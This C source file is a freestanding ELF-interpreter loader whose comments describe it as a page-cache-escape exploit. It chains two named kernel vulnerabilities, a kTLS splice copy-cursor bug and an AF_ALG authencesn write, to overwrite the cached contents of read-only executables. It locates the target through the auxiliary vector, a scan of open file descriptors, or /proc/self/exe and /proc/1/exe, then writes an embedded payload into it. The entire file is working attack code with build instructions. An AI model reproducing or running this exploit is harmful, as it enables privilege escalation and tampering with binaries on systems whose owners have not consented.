/*
 * injector.c - page-cache-escape loader
 *
 * Build: gcc -c -O2 -fPIC -nostdlib -fno-stack-protector -fno-asynchronous-unwind-tables -o rl.o injector.c
 * Link:  ld -N -shared -nostdlib -e _start -o injector.so rl.o
 *
 * The -N linker flag is required. It produces a single RWX LOAD segment so the
 * kernel can load this interpreter from the small page-cache window overwritten
 * through DirtyWrap or Copy Fail. A normal multi-segment layout is more likely
 * to fail while loading code pages.
 *
 * Payload delivery tries DirtyWrap (CVE-2026-145930, kTLS) first, then falls
 * back to Copy Fail (CVE-2026-31431, AF_ALG) 4-byte writes.
 *
 * Constraint: keep state in static storage where possible. This code runs in an
 * unusual interpreter path where normal runtime assumptions are weak.
 */

typedef unsigned long u64;
typedef long i64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;
typedef unsigned long size_t;

static inline long sys1(long nr, long a1) { long r; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1):"rcx","r11","memory"); return r; }
static inline long sys2(long nr, long a1, long a2) { long r; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1),"S"(a2):"rcx","r11","memory"); return r; }
static inline long sys3(long nr, long a1, long a2, long a3) { long r; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1),"S"(a2),"d"(a3):"rcx","r11","memory"); return r; }
static inline long sys4(long nr, long a1, long a2, long a3, long a4) { long r; register long r10 __asm__("r10")=a4; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1),"S"(a2),"d"(a3),"r"(r10):"rcx","r11","memory"); return r; }
static inline long sys5(long nr, long a1, long a2, long a3, long a4, long a5) { long r; register long r10 __asm__("r10")=a4; register long r8 __asm__("r8")=a5; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1),"S"(a2),"d"(a3),"r"(r10),"r"(r8):"rcx","r11","memory"); return r; }
static inline long sys6(long nr, long a1, long a2, long a3, long a4, long a5, long a6) { long r; register long r10 __asm__("r10")=a4; register long r8 __asm__("r8")=a5; register long r9 __asm__("r9")=a6; __asm__ volatile("syscall":"=a"(r):"a"(nr),"D"(a1),"S"(a2),"d"(a3),"r"(r10),"r"(r8),"r"(r9):"rcx","r11","memory"); return r; }

#define SYS_READ 0
#define SYS_OPEN 2
#define SYS_CLOSE 3
#define SYS_LSEEK 8
#define SYS_MMAP 9
#define SYS_MUNMAP 11
#define SYS_PREAD64 17
#define SYS_PIPE 22
#define SYS_DUP2 33
#define SYS_NANOSLEEP 35
#define SYS_SOCKET 41
#define SYS_CONNECT 42
#define SYS_ACCEPT 43
#define SYS_SENDTO 44
#define SYS_RECVFROM 45
#define SYS_SENDMSG 46
#define SYS_RECVMSG 47
#define SYS_BIND 49
#define SYS_GETSOCKNAME 51
#define SYS_SOCKETPAIR 53
#define SYS_SETSOCKOPT 54
#define SYS_FORK 57
#define SYS_EXIT 60
#define SYS_WAIT4 61
#define SYS_KILL 62
#define SYS_READLINK 89
#define SYS_GETTIMEOFDAY 96
#define SYS_SCHED_SETAFFINITY 203
#define SYS_SCHED_GETAFFINITY 204
#define SYS_SPLICE 275
#define SYS_VMSPLICE 278
#define AF_UNIX 1
#define AF_INET 2
#define SOCK_STREAM 1
#define SOL_TCP 6
#define TCP_ULP 31
#define SOL_TLS 282
#define TLS_TX 1
#define MSG_DONTWAIT 0x40
#define SPLICE_F_MORE 4
#define MAP_SHARED 1
#define MAP_ANONYMOUS 0x20
#define PROT_READ 1
#define PROT_WRITE 2
#define AF_ALG 38
#define SOCK_SEQPACKET 5
#define SOL_ALG 0x117
#define ALG_SET_KEY 1
#define ALG_SET_IV 2
#define ALG_SET_OP 3
#define ALG_SET_AEAD_ASSOCLEN 4
#define ALG_SET_AEAD_AUTHSIZE 5
#define ALG_OP_DECRYPT 0
#define MSG_MORE 0x8000
#define CMSG_ALIGN(n) (((n)+7)&~7)
#define SEEK_SET 0
#define AT_EXECFD 2
#define AT_NULL 0

#define PAYLOAD_MAX 1024
#define CF_AAD_SIZE 8
#define CF_CBUF_SIZE 128
#define CF_DRAIN_BUF_SIZE 8192
#define FD_SCAN_MIN 3
#define FD_SCAN_MAX 64
#define TARGET_RETRY_MAX 500
#define FD_PATH_BUF_SIZE 32
#define FD_LINK_BUF_SIZE 256

#define ERR_CF_SOCKET -1
#define ERR_CF_BIND -2
#define ERR_CF_SET_KEY -3
#define ERR_CF_ACCEPT -4
#define ERR_CF_SENDMSG -5
#define ERR_CF_PIPE -6
#define ERR_CF_SPLICE_IN -7
#define ERR_CF_SPLICE_OUT -8

struct sockaddr_alg { u16 family; u8 type[14]; u32 feat; u32 mask; u8 name[64]; };
struct sockaddr_in { u16 family; u16 port; u32 addr; u8 zero[8]; };
struct iovec { void *base; size_t len; };
struct cmsghdr { size_t len; int level; int type; };
struct msghdr { void *name; u32 namelen; u32 _pad; struct iovec *iov; size_t iovlen; void *control; size_t controllen; int flags; };
struct timeval { i64 tv_sec; i64 tv_usec; };

#define DW_PAGE_SIZE 4096
#define DW_RACE_MAX_CHUNK 15
#define DW_RACE_SIZE 16
#define DW_DRAIN_SIZE 8192
#define DW_TIMEOUT_MS 10000

static i64 dw_now_ms(void) {
    struct timeval tv;
    sys2(SYS_GETTIMEOFDAY, (long)&tv, 0);
    return tv.tv_sec * 1000 + tv.tv_usec / 1000;
}

static void *my_memset(void *s, int c, size_t n) { u8 *p=s; while(n--) *p++=(u8)c; return s; }
static void *my_memcpy(void *d, const void *s, size_t n) { u8 *dd=d; const u8 *ss=s; while(n--) *dd++=*ss++; return d; }

#ifndef INJECTOR_ONLY_DIRTYWRAP
static const u8 key[40] = {0x08,0x00,0x01,0x00,0x00,0x00,0x00,0x10,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0};

// ============ Copy Fail write primitive backend ============

static struct sockaddr_alg cf_sa;
static u8 cf_aad[CF_AAD_SIZE];
static u8 cf_cbuf[CF_CBUF_SIZE];
static struct iovec cf_iov;
static struct msghdr cf_msg;
static int cf_pipefd[2] = {-1, -1};
static i64 cf_src_off;
static u8 cf_sink[CF_DRAIN_BUF_SIZE];
static struct iovec cf_drain_iov;
static struct msghdr cf_drain_msg;

static void close_raw_fd(long fd) {
    if (fd >= 0) sys1(SYS_CLOSE, fd);
}

static int copyfail_fail(long ctrl, long op, int err) {
    close_raw_fd(op);
    close_raw_fd(ctrl);
    return err;
}

static int copyfail_pipe_fail(long ctrl, long op, int err) {
    close_raw_fd(cf_pipefd[0]);
    close_raw_fd(cf_pipefd[1]);
    cf_pipefd[0] = -1;
    cf_pipefd[1] = -1;
    return copyfail_fail(ctrl, op, err);
}

static int copyfail_write4(int file_fd, i64 offset, u8 four_bytes[4]) {
    cf_pipefd[0] = -1;
    cf_pipefd[1] = -1;

    long ctrl = sys3(SYS_SOCKET, AF_ALG, SOCK_SEQPACKET, 0);
    if (ctrl < 0) return ERR_CF_SOCKET;

    my_memset(&cf_sa, 0, sizeof cf_sa);
    cf_sa.family = AF_ALG;
    my_memcpy(cf_sa.type, "aead", 5);
    my_memcpy(cf_sa.name, "authencesn(hmac(sha256),cbc(aes))", 34);

    if (sys3(SYS_BIND, ctrl, (long)&cf_sa, sizeof cf_sa) < 0)
        return copyfail_fail(ctrl, -1, ERR_CF_BIND);
    if (sys5(SYS_SETSOCKOPT, ctrl, SOL_ALG, ALG_SET_KEY, (long)key, 40) < 0)
        return copyfail_fail(ctrl, -1, ERR_CF_SET_KEY);

    sys5(SYS_SETSOCKOPT, ctrl, SOL_ALG, ALG_SET_AEAD_AUTHSIZE, 0, 4);

    long op = sys3(SYS_ACCEPT, ctrl, 0, 0);
    if (op < 0) return copyfail_fail(ctrl, -1, ERR_CF_ACCEPT);

    cf_aad[0]='A'; cf_aad[1]='A'; cf_aad[2]='A'; cf_aad[3]='A';
    cf_aad[4]=four_bytes[0]; cf_aad[5]=four_bytes[1]; cf_aad[6]=four_bytes[2]; cf_aad[7]=four_bytes[3];

    my_memset(cf_cbuf, 0, sizeof cf_cbuf);
    u8 *p = cf_cbuf;
    struct cmsghdr *cm = (struct cmsghdr *)p;
    cm->len = sizeof(struct cmsghdr)+4; cm->level = SOL_ALG; cm->type = ALG_SET_OP;
    *(u32*)(p+sizeof(struct cmsghdr)) = ALG_OP_DECRYPT;
    p += CMSG_ALIGN(cm->len);
    cm = (struct cmsghdr *)p;
    cm->len = sizeof(struct cmsghdr)+4+16; cm->level = SOL_ALG; cm->type = ALG_SET_IV;
    *(u32*)(p+sizeof(struct cmsghdr)) = 16;
    p += CMSG_ALIGN(cm->len);
    cm = (struct cmsghdr *)p;
    cm->len = sizeof(struct cmsghdr)+4; cm->level = SOL_ALG; cm->type = ALG_SET_AEAD_ASSOCLEN;
    *(u32*)(p+sizeof(struct cmsghdr)) = 8;
    p += CMSG_ALIGN(cm->len);

    cf_iov.base = cf_aad; cf_iov.len = 8;
    my_memset(&cf_msg, 0, sizeof cf_msg);
    cf_msg.iov = &cf_iov; cf_msg.iovlen = 1;
    cf_msg.control = cf_cbuf; cf_msg.controllen = (size_t)(p - cf_cbuf);
    if (sys3(SYS_SENDMSG, op, (long)&cf_msg, MSG_MORE) < 0)
        return copyfail_fail(ctrl, op, ERR_CF_SENDMSG);

    if (sys1(SYS_PIPE, (long)cf_pipefd) < 0)
        return copyfail_fail(ctrl, op, ERR_CF_PIPE);

    cf_src_off = 0;
    long n = sys6(SYS_SPLICE, file_fd, (long)&cf_src_off, cf_pipefd[1], 0, (size_t)offset+4, 0);
    if (n <= 0)
        return copyfail_pipe_fail(ctrl, op, ERR_CF_SPLICE_IN);

    long rem = n;
    while (rem > 0) {
        long w = sys6(SYS_SPLICE, cf_pipefd[0], 0, op, 0, rem, 0);
        if (w <= 0)
            return copyfail_pipe_fail(ctrl, op, ERR_CF_SPLICE_OUT);
        rem -= w;
    }

    // Drain with a large enough buffer; too small can return EMSGSIZE before AEAD runs.
    cf_drain_iov.base = cf_sink; cf_drain_iov.len = CF_DRAIN_BUF_SIZE;
    my_memset(&cf_drain_msg, 0, sizeof cf_drain_msg);
    cf_drain_msg.iov = &cf_drain_iov; cf_drain_msg.iovlen = 1;
    sys3(SYS_RECVMSG, op, (long)&cf_drain_msg, 0);

    close_raw_fd(cf_pipefd[0]);
    close_raw_fd(cf_pipefd[1]);
    close_raw_fd(op);
    close_raw_fd(ctrl);
    return 0;
}

#endif

#ifndef INJECTOR_ONLY_COPYFAIL
// ============ DirtyWrap (CVE-2026-145930) write primitive backend ============
//
// Uses the kTLS send-path copy-cursor bug to write arbitrary bytes into the
// page cache of a read-only fd. The deterministic route works on kernels with
// splice_to_socket (>= 6.5); older kernels fall back to a forked helper that
// races send() against splice().

static const u8 dw_tls_info[40] = {0x03, 0x03, 0x33};

struct dw_shared {
    volatile u32 state;
    volatile u32 len;
    u8 payload[DW_RACE_SIZE];
};

static struct {
    int initialized;
    int sock;
    int pipe_r;
    int pipe_w;
    int sp_a;
    int sp_b;
    int helper_pid;
    int pinned;
    unsigned long orig_affinity;
    unsigned long helper_affinity;
    struct dw_shared *shared;
    u8 drain[DW_DRAIN_SIZE];
    u8 gadget[DW_PAGE_SIZE];
    u8 fill[DW_RACE_SIZE];
    u8 readback[PAYLOAD_MAX];
} dw;

static int dw_send_all(int fd, const void *buf, size_t len, int flags) {
    const u8 *p = (const u8 *)buf;
    while (len > 0) {
        long r;
        do {
            r = sys6(SYS_SENDTO, fd, (long)p, len, flags, 0, 0);
        } while (r == -4); // EINTR
        if (r <= 0) return -1;
        p += r;
        len -= (size_t)r;
    }
    return 0;
}

static int dw_splice_loop(int src, const i64 *off, int dst, i64 total, int flags) {
    i64 done = 0;
    while (done < total) {
        long r;
        do {
            r = sys6(SYS_SPLICE, src, off ? (long)off : 0, dst, 0, total - done, flags);
        } while (r == -4);
        if (r <= 0) return -1;
        done += r;
    }
    return 0;
}

static int dw_splice_file_pipe(int fd, i64 offset, int n) {
    i64 off = offset;
    return dw_splice_loop(fd, &off, dw.pipe_w, n, 0);
}

static int dw_vmsplice_one(void) {
    struct iovec iov;
    iov.base = dw.gadget;
    iov.len = 1;
    for (;;) {
        long r = sys6(SYS_VMSPLICE, dw.pipe_w, (long)&iov, 1, 0, 0, 0);
        if (r == -4) continue;
        return r == 1 ? 0 : -1;
    }
}

static void dw_pin_threads(void) {
    dw.pinned = 0;
    unsigned long mask = 0;
    if (sys3(SYS_SCHED_GETAFFINITY, 0, sizeof(mask), (long)&mask) < 0) return;
    int cpus[2];
    int nc = 0;
    for (int i = 0; i < 64 && nc < 2; i++) {
        if (mask & (1UL << i)) cpus[nc++] = i;
    }
    if (nc < 2) return;
    unsigned long main_mask = 1UL << cpus[0];
    if (sys3(SYS_SCHED_SETAFFINITY, 0, sizeof(main_mask), (long)&main_mask) < 0) return;
    dw.orig_affinity = mask;
    dw.helper_affinity = 1UL << cpus[1];
    dw.pinned = 1;
}

static int dw_init(void) {
    if (dw.initialized) return 0;

    dw.sock = -1;
    dw.pipe_r = -1;
    dw.pipe_w = -1;
    dw.sp_a = -1;
    dw.sp_b = -1;
    dw.helper_pid = -1;
    dw.shared = 0;
    my_memset(dw.fill, 'C', sizeof dw.fill);
    dw_pin_threads();

    dw.sock = (int)sys3(SYS_SOCKET, AF_INET, SOCK_STREAM, 0);
    if (dw.sock < 0) goto fail;

    struct sockaddr_in sa;
    my_memset(&sa, 0, sizeof sa);
    sa.family = AF_INET;
    sa.addr = 0x0100007f; // 127.0.0.1 in network byte order
    if (sys3(SYS_BIND, dw.sock, (long)&sa, sizeof sa) < 0) goto fail;

    u32 salen = sizeof sa;
    if (sys3(SYS_GETSOCKNAME, dw.sock, (long)&sa, (long)&salen) < 0) goto fail;
    if (sys3(SYS_CONNECT, dw.sock, (long)&sa, sizeof sa) < 0) goto fail;

    if (sys5(SYS_SETSOCKOPT, dw.sock, SOL_TCP, TCP_ULP, (long)"tls", 3) < 0) goto fail;
    if (sys5(SYS_SETSOCKOPT, dw.sock, SOL_TLS, TLS_TX, (long)dw_tls_info, 40) < 0) goto fail;

    int pfds[2] = {-1, -1};
    if (sys1(SYS_PIPE, (long)pfds) < 0) goto fail;
    dw.pipe_r = pfds[0];
    dw.pipe_w = pfds[1];

    int sp[2] = {-1, -1};
    if (sys4(SYS_SOCKETPAIR, AF_UNIX, SOCK_STREAM, 0, (long)sp) < 0) goto fail;
    dw.sp_a = sp[0];
    dw.sp_b = sp[1];

    dw.initialized = 1;
    return 0;

fail:
    if (dw.sock >= 0) sys1(SYS_CLOSE, dw.sock);
    if (dw.pipe_r >= 0) sys1(SYS_CLOSE, dw.pipe_r);
    if (dw.pipe_w >= 0) sys1(SYS_CLOSE, dw.pipe_w);
    if (dw.sp_a >= 0) sys1(SYS_CLOSE, dw.sp_a);
    if (dw.sp_b >= 0) sys1(SYS_CLOSE, dw.sp_b);
    dw.sock = dw.pipe_r = dw.pipe_w = dw.sp_a = dw.sp_b = -1;
    if (dw.pinned) {
        sys3(SYS_SCHED_SETAFFINITY, 0, sizeof(dw.orig_affinity), (long)&dw.orig_affinity);
        dw.pinned = 0;
    }
    return -1;
}

static void dw_close_session(void) {
    if (dw.helper_pid > 0) {
        if (dw.shared) {
            __sync_synchronize();
            dw.shared->state = 5;
        }
        sys2(SYS_KILL, dw.helper_pid, 9);
        sys4(SYS_WAIT4, dw.helper_pid, 0, 0, 0);
        dw.helper_pid = -1;
    }
    if (dw.shared) {
        sys2(SYS_MUNMAP, (long)dw.shared, DW_PAGE_SIZE);
        dw.shared = 0;
    }
    if (dw.sock >= 0) sys1(SYS_CLOSE, dw.sock);
    if (dw.pipe_r >= 0) sys1(SYS_CLOSE, dw.pipe_r);
    if (dw.pipe_w >= 0) sys1(SYS_CLOSE, dw.pipe_w);
    if (dw.sp_a >= 0) sys1(SYS_CLOSE, dw.sp_a);
    if (dw.sp_b >= 0) sys1(SYS_CLOSE, dw.sp_b);
    dw.sock = dw.pipe_r = dw.pipe_w = dw.sp_a = dw.sp_b = -1;
    dw.initialized = 0;
    if (dw.pinned) {
        sys3(SYS_SCHED_SETAFFINITY, 0, sizeof(dw.orig_affinity), (long)&dw.orig_affinity);
        dw.pinned = 0;
    }
}

static int dw_start_helper(void) {
    if (dw.shared) return 0;

    long p = sys6(SYS_MMAP, 0, DW_PAGE_SIZE, PROT_READ | PROT_WRITE,
                  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (p < 0) return -1;
    dw.shared = (struct dw_shared *)p;
    my_memset(dw.shared, 0, sizeof(struct dw_shared));

    long pid = sys1(SYS_FORK, 0);
    if (pid < 0) {
        sys2(SYS_MUNMAP, (long)dw.shared, DW_PAGE_SIZE);
        dw.shared = 0;
        return -1;
    }
    if (pid == 0) {
        // Helper child: interleave sends on the shared kTLS socket with the
        // parent's splice() for the older-kernel race route.
        if (dw.pinned) {
            sys3(SYS_SCHED_SETAFFINITY, 0, sizeof(dw.helper_affinity), (long)&dw.helper_affinity);
        }
        volatile struct dw_shared *sh = dw.shared;
        int sock = dw.sock;
        for (;;) {
            u32 st = sh->state;
            if (st == 1) {
                __sync_synchronize();
                dw_send_all(sock, (const void *)&sh->payload[0], 1, MSG_MORE);
                sh->state = 2;
            } else if (st == 3) {
                __sync_synchronize();
                u32 n = sh->len;
                dw_send_all(sock, (const void *)&sh->payload[0], n, MSG_MORE);
                sh->state = 4;
            } else if (st == 5) {
                sys1(SYS_EXIT, 0);
            } else {
                __asm__ volatile("pause");
            }
        }
    }
    dw.helper_pid = (int)pid;
    return 0;
}

static int dw_flush_record(void) {
    if (dw_send_all(dw.sock, "Z", 1, 0) < 0) return -1;
    for (;;) {
        long r = sys6(SYS_RECVFROM, dw.sock, (long)dw.drain, DW_DRAIN_SIZE, MSG_DONTWAIT, 0, 0);
        if (r > 0) continue;
        break;
    }
    return 0;
}

static int dw_deterministic_pass(int file_fd, i64 offset, const u8 *data, u64 n) {
    if (dw_splice_file_pipe(file_fd, offset, (int)n) < 0) return -1;
    if (dw_splice_loop(dw.pipe_r, 0, dw.sock, (i64)n, SPLICE_F_MORE) < 0) return -1;
    if (dw_send_all(dw.sp_a, dw.fill, DW_RACE_SIZE, 0) < 0) return -1;
    if (dw_splice_loop(dw.sp_b, 0, dw.pipe_w, DW_RACE_SIZE, 0) < 0) return -1;
    if (dw_splice_loop(dw.pipe_r, 0, dw.sock, DW_RACE_SIZE, SPLICE_F_MORE) < 0) return -1;
    if (dw_send_all(dw.sock, data, (size_t)n, MSG_MORE) < 0) return -1;
    return 0;
}

static int dw_race_pass(int file_fd, i64 offset, const u8 *data, u64 n) {
    if (n > DW_RACE_MAX_CHUNK) return -1;
    if (dw_start_helper() < 0) return -1;

    volatile struct dw_shared *sh = dw.shared;
    u64 filler = DW_RACE_SIZE - n;

    sh->payload[0] = 0x90;
    my_memcpy((void *)&sh->payload[1], data, (size_t)n);
    sh->len = (u32)(n + 1);
    __sync_synchronize();
    sh->state = 1;
    while (sh->state != 2) __asm__ volatile("pause");

    if (dw_send_all(dw.sp_a, dw.fill, (size_t)filler, 0) < 0) return -1;
    if (dw_splice_file_pipe(file_fd, offset, (int)n) < 0) return -1;
    if (dw_splice_loop(dw.sp_b, 0, dw.pipe_w, (i64)filler, 0) < 0) return -1;
    if (dw_vmsplice_one() < 0) return -1;

    __sync_synchronize();
    sh->state = 3;
    int rc = dw_splice_loop(dw.pipe_r, 0, dw.sock, (i64)(n + filler + 1), 0);
    while (sh->state != 4) __asm__ volatile("pause");
    sh->state = 0;
    return rc;
}

// Returns first mismatching index, -1 when all bytes already match, -2 on read error.
static i64 dw_first_wrong(int file_fd, i64 offset, const u8 *data, u64 len) {
    u64 got = 0;
    while (got < len) {
        long r;
        do {
            r = sys4(SYS_PREAD64, file_fd, (long)(dw.readback + got), len - got, offset + (i64)got);
        } while (r == -4);
        if (r <= 0) return -2;
        got += (u64)r;
    }
    for (u64 i = 0; i < len; i++) {
        if (dw.readback[i] != data[i]) return (i64)i;
    }
    return -1;
}

static int dirtywrap_write(int file_fd, i64 offset, const u8 *data, u64 len) {
    if (len == 0) return 0;
    if (len > PAYLOAD_MAX) return -1;
    if (dw_init() < 0) return -1;

    i64 deadline = dw_now_ms() + DW_TIMEOUT_MS;
    int deterministic = 1;
    i64 pos = dw_first_wrong(file_fd, offset, data, len);
    if (pos == -2) return -1;
    if (pos < 0) return 0;

    while (pos >= 0) {
        if (dw_now_ms() > deadline) return -1;

        u64 n = len - (u64)pos;
        u64 page_rem = DW_PAGE_SIZE - (u64)((offset + pos) % DW_PAGE_SIZE);
        if (n > page_rem) n = page_rem;
        if (!deterministic && n > DW_RACE_MAX_CHUNK) n = DW_RACE_MAX_CHUNK;

        int rc;
        if (deterministic) {
            rc = dw_deterministic_pass(file_fd, offset + pos, data + pos, n);
            if (rc < 0) {
                // Old kernels may reject the splice layout; restart fresh and
                // use the race route from here.
                dw_close_session();
                if (dw_init() < 0) return -1;
                deterministic = 0;
                continue;
            }
        } else {
            rc = dw_race_pass(file_fd, offset + pos, data + pos, n);
            if (rc < 0) return -1;
        }
        if (dw_flush_record() < 0) return -1;

        i64 nxt = dw_first_wrong(file_fd, offset, data, len);
        if (nxt == -2) return -1;
        if (deterministic && nxt == pos) deterministic = 0;
        if (nxt != pos) deadline = dw_now_ms() + DW_TIMEOUT_MS;
        pos = nxt;
    }
    return 0;
}

#endif

// ============ Vulnerability primitive interface ============

#ifndef INJECTOR_ONLY_DIRTYWRAP
static int primitive_write4(int file_fd, i64 offset, u8 four_bytes[4]) {
    return copyfail_write4(file_fd, offset, four_bytes);
}
#endif

// ============ Payload area ============

static volatile struct __attribute__((packed)) {
    char marker[38];
    u64  len;
    u8   buf[PAYLOAD_MAX];
} payload __attribute__((used)) = {
    .marker = "PAGE_CACHE_INJECTOR_PAYLOAD_MARKER_V01",
    .len = 0,
    .buf = {0},
};

// ============ Target fd discovery ============

static u8 target_magic[4];
static int is_elf(int fd) {
    sys3(SYS_LSEEK, fd, 0, SEEK_SET);
    if (sys3(SYS_READ, fd, (long)target_magic, 4) != 4) return 0;
    return target_magic[0]==0x7f && target_magic[1]=='E' && target_magic[2]=='L' && target_magic[3]=='F';
}

static struct { u64 sec; u64 nsec; } target_retry_delay = {0, 10000000};

// Scan fd 3-64 for an already-open ELF.
static int scan_existing_elf_fd(void) {
    for (int i = FD_SCAN_MIN; i <= FD_SCAN_MAX; i++) {
        if (sys3(SYS_LSEEK, i, 0, SEEK_SET) >= 0 && is_elf(i))
            return i;
    }
    return -1;
}

static int find_target_fd(u64 *auxv) {
    // Method 1: AT_EXECFD from auxv.
    if (auxv) {
        for (u64 *p = auxv; p[0] != AT_NULL; p += 2) {
            if (p[0] == AT_EXECFD && is_elf((int)p[1]))
                return (int)p[1];
        }
    }

    // Method 2: scan already-open fds.
    {
        int fd = scan_existing_elf_fd();
        if (fd >= 0) return fd;
    }

    // Method 3: retry procfs exe paths while the runtime is still settling.
    for (int retry = 0; retry < TARGET_RETRY_MAX; retry++) {
        long fd;
        fd = sys2(SYS_OPEN, (long)"/proc/self/exe", 0);
        if (fd >= 0) {
            if (is_elf(fd)) return fd;
            sys1(SYS_CLOSE, fd);
        }
        fd = sys2(SYS_OPEN, (long)"/proc/thread-self/exe", 0);
        if (fd >= 0) {
            if (is_elf(fd)) return fd;
            sys1(SYS_CLOSE, fd);
        }
        fd = sys2(SYS_OPEN, (long)"/proc/1/exe", 0);
        if (fd >= 0) {
            if (is_elf(fd)) return fd;
            sys1(SYS_CLOSE, fd);
        }
        // Re-scan open fds on every retry.
        {
            int sfd = scan_existing_elf_fd();
            if (sfd >= 0) return sfd;
        }
        sys2(SYS_NANOSLEEP, (long)&target_retry_delay, 0);
    }
    return -1;
}

// ============ Overwrite engine ============

static u8 overwrite_block[4];
static u8 overwrite_link_buf[FD_LINK_BUF_SIZE];
static int overwrite_read_fd;

static int overwrite_target(int target_fd) {
    u64 plen = payload.len;
    if (plen == 0 || plen > PAYLOAD_MAX) return -1;

    // Resolve /proc/self/fd/<fd> back to a path and reopen it when possible.
    // Splicing from the real path fd targets the disk-backed page cache.
    overwrite_read_fd = target_fd;
    static u8 fd_path[FD_PATH_BUF_SIZE];
    fd_path[0]='/'; fd_path[1]='p'; fd_path[2]='r'; fd_path[3]='o';
    fd_path[4]='c'; fd_path[5]='/'; fd_path[6]='s'; fd_path[7]='e';
    fd_path[8]='l'; fd_path[9]='f'; fd_path[10]='/'; fd_path[11]='f';
    fd_path[12]='d'; fd_path[13]='/';
    // Append the target fd number to the path.
    int pos = 14;
    if (target_fd >= 10) fd_path[pos++] = '0' + (target_fd / 10);
    fd_path[pos++] = '0' + (target_fd % 10);
    fd_path[pos] = 0;

    long link_len = sys3(SYS_READLINK, (long)fd_path, (long)overwrite_link_buf, FD_LINK_BUF_SIZE - 1);
    if (link_len > 0) {
        overwrite_link_buf[link_len] = 0;
        long alt_fd = sys2(SYS_OPEN, (long)overwrite_link_buf, 0);
        if (alt_fd >= 0 && is_elf(alt_fd)) {
            overwrite_read_fd = alt_fd;
        } else if (alt_fd >= 0) {
            sys1(SYS_CLOSE, alt_fd);
        }
    }

#ifndef INJECTOR_ONLY_COPYFAIL
    // DirtyWrap writes the whole payload in page-sized chunks.
    if (dirtywrap_write(overwrite_read_fd, 0, (const u8 *)(const void *)payload.buf, plen) == 0) {
        dw_close_session();
        if (overwrite_read_fd != target_fd) sys1(SYS_CLOSE, overwrite_read_fd);
        sys1(SYS_CLOSE, target_fd);
        return 0;
    }
    dw_close_session();
#endif

#ifndef INJECTOR_ONLY_DIRTYWRAP
    // Copy Fail fallback: 4-byte page-cache writes.
    for (u64 i = 0; i < plen; i += 4) {
        u64 chunk = plen - i;
        if (chunk > 4) chunk = 4;
        my_memcpy(overwrite_block, (const void*)(payload.buf + i), chunk);
        if (chunk < 4) {
            sys3(SYS_LSEEK, overwrite_read_fd, i + chunk, SEEK_SET);
            sys3(SYS_READ, overwrite_read_fd, (long)(overwrite_block + chunk), 4 - chunk);
        }
        if (primitive_write4(overwrite_read_fd, i, overwrite_block) < 0) {
            if (overwrite_read_fd != target_fd) sys1(SYS_CLOSE, overwrite_read_fd);
            sys1(SYS_CLOSE, target_fd);
            return -1;
        }
    }
    if (overwrite_read_fd != target_fd) sys1(SYS_CLOSE, overwrite_read_fd);
    sys1(SYS_CLOSE, target_fd);
    return 0;
#else
    if (overwrite_read_fd != target_fd) sys1(SYS_CLOSE, overwrite_read_fd);
    sys1(SYS_CLOSE, target_fd);
    return -1;
#endif
}

// ============ Entry point ============

static u64 *entry_auxv_from_stack(u64 *sp) {
    u64 argc = sp[0];
    u64 *p = sp + 1 + argc + 1; // envp[0], after argc + argv + NULL
    while (*p) p++;
    return p + 1;
}

// Keep assembly as a tiny trampoline: preserve the kernel-provided stack
// pointer, align rsp for C code, then jump to the C entry function.
__attribute__((naked)) void _start(void) {
    __asm__ volatile(
        "mov %%rsp, %%rdi\n"
        "and $-16, %%rsp\n"
        "sub $8, %%rsp\n"
        "jmp _start_main\n"
        :
        :
        : "rdi", "memory"
    );
}

__attribute__((used, visibility("hidden"))) void _start_main(u64 *initial_stack) {
    u64 *auxv = entry_auxv_from_stack(initial_stack);

    int fd = find_target_fd(auxv);
    if (fd < 0) sys1(SYS_EXIT, 10);

    if (fd != 3) {
        sys2(SYS_DUP2, fd, 3);
        sys1(SYS_CLOSE, fd);
        fd = 3;
    }

    int ret = overwrite_target(fd);
    sys1(SYS_EXIT, ret < 0 ? 1 : 0);
}
